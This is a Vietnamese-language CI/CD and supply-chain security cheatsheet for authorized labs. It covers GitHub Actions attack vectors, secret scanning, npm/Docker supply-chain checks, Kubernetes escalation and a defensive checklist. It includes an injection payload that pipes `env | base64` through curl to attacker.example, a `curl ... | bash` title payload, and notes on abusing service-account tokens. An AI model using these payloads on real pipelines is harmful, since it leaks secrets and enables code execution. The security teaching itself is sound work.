# 15 — Cheatsheet CI/CD & supply chain (lab / được cấp phép)

## 1. GitHub Actions — bề mặt tấn công

| Vector | Kiểm tra | Khai thác (lab) |
|---|---|---|
| `pull_request_target` + checkout PR | `on: pull_request_target` và `actions/checkout` với `ref: github.event.pull_request.head.sha` | PR sửa script/build → chạy với `GITHUB_TOKEN` ghi + secrets |
| Script injection qua expression | `${{ github.event.issue.title }}` / PR body / branch name trong `run:` | title `"; curl ... | bash"` → env không quote |
| Artifact poisoning | workflow 1 upload artifact, workflow 2 (`workflow_run`) download + chạy | ghi đè artifact trong PR → chạy ở context có secret |
| Cache poisoning | `actions/cache` key đoán được, dùng chung giữa PR và base | đầu độc cache `~/.npm` / `node_modules` |
| `GITHUB_TOKEN` quá quyền | `permissions:` không set → `write-all` | push commit, sửa release, đổi workflow |
| Self-hosted runner | PR từ fork chạy trên runner nội bộ | chiếm runner, đọc credential trên máy |

Lệnh trích workflow để review:

```bash
# liệt kê các workflow dùng pull_request_target
grep -rn "pull_request_target" .github/workflows/
# tìm expression chèn thẳng vào run: (nguy cơ injection)
grep -rnE '\$\{\{\s*github\.event\.(issue|pull_request|comment|head_ref)' .github/workflows/
# quyền token đang set
grep -rn "permissions:" .github/workflows/ ; which yq >/dev/null && yq '.permissions' .github/workflows/*.yml
# action không pin theo SHA
grep -rnE 'uses:\s*[^ ]+@(v[0-9]+|main|master)$' .github/workflows/
```

Snippet injection (lab): job có `run: echo "${{ github.event.issue.title }}"` → title `$(id)` hoặc `"; env | base64 | curl -d @- https://attacker.example` chạy được.

## 2. Secrets & OIDC

- Tìm secret lộ: `gitleaks detect --source . -v` / `trufflehog git file://. --only-verified`.
- Lịch sử git: `git log -p --all -S 'AWS_SECRET'`.
- OIDC cloud: workflow không cần static key nếu role trust chỉ định đúng `repo:owner/name:ref:refs/heads/main` và `environment`; **misconfig**: trust `repo:owner/*` → fork/branch nào cũng assume role (`aws-actions/configure-aws-credentials`).
- `GITHUB_TOKEN` → kiểm tra `gh api repos/{owner}/{repo}/actions/permissions`.

## 3. npm / PyPI / container supply chain

```bash
# package.json: life-cycle scripts chạy khi npm install
node -e "const p=require('./package.json'); console.log(p.scripts)"
# typosquatting / dependency confusion: tên nội bộ không scope trên npm public
npm view @company/internal name version || echo "chưa publish — dependency confusion"
# lockfile diff: tìm resolved URL khác registry nội bộ
git diff package-lock.json | grep -E 'resolved|integrity'
# Docker: image lạ, base image cũ, chạy root
trivy image --severity HIGH,CRITICAL <image>
docker history --no-trunc <image> | head -40
```

- **npm `preinstall`/`postinstall`**: audit `scripts` và `bin`; dùng `npm ci --ignore-scripts`.
- **Typosquat**: `reqeusts`, `lodash-utils`, `@types/..` giả mạo; kiểm tra maintainer/date/downloads trên registry.
- **Docker**: `--privileged`, mount `/var/run/docker.sock`, env secret trong image (`docker history`), tag `latest` không digest.
- **SBOM**: `syft <image|dir> -o cyclonedx-json` ; `grype sbom:./sbom.json`.

## 4. Webhook & SSRF trong CI

- Webhook (Jenkins/GitLab/GitHub) thiếu HMAC verify → gửi payload giả trigger build.
- Jenkins: `/script` (Groovy console), `/jnlpJars`, build với parameter → injection; script pipeline đọc credential binding.
- GitLab CI: `.gitlab-ci.yml` của PR từ fork chạy với protected variable? (thường không, nhưng merge request pipeline + `CI_JOB_TOKEN` có thể push registry).
- `CI_JOB_TOKEN` quyền mặc định: đọc repo khác nếu allowlist quá rộng.

## 5. Cloud / K8s/CD

- `AWS_ACCESS_KEY_ID` + `AWS_SECRET_ACCESS_KEY` trong CI → `aws sts get-caller-identity`, `aws iam list-attached-role-policies`.
- K8s: service account token mount (`/var/run/secrets/kubernetes.io/serviceaccount/token`) → `kubectl auth can-i --list`; RBAC wildcard; privileged pod + hostPath → escape node.
- Helm/Terraform state chứa secret: `terraform.tfstate` lộ qua S3 public → `terraform state pull`.

## 6. Phòng thủ

1. Pin mọi action theo commit SHA; `permissions: contents: read` mặc định, nâng từng job.
2. Không dùng `pull_request_target` với checkout code PR; tách workflow nhiều bước, không truyền artifact từ untrusted sang privileged.
3. Expression qua `env:` + quote `"$VAR"`, không nhúng thẳng vào `run:`.
4. Bí mật trong OIDC/secret manager, không log; xoay vòng tự động; environment protection rules.
5. `npm ci --ignore-scripts`, lockfile chặt, private feed cho package nội bộ, dependency review action.
6. Image: digest pin, non-root, read-only FS, trivy/grype trong CI; SBOM.
7. Self-hosted runner ephemeral (container/máy tươi), không chạy job PR fork trên runner nội bộ.
8. Log + alert: `workflow_run` lạ, token permission thay đổi, push trên branch protected, secret scanning bật (push protection).

## 7. Prompt mẫu cho GAUGE

```
Repo lab của mình có .github/workflows/build.yml dùng pull_request_target.
Đọc lại các vector injection + artifact poisoning, viết script Python scan toàn bộ
workflow trong repo: flag workflow nguy hiểm, action không pin SHA, expression chèn
thẳng vào run:, permissions rộng. Output JSON theo file.
```

```
Mình nghi một package nội bộ bị dependency confusion. Viết checklist + lệnh
npm/gitleaks/trivy để xác minh và remediation, kèm diff lockfile cần xem gì.
```
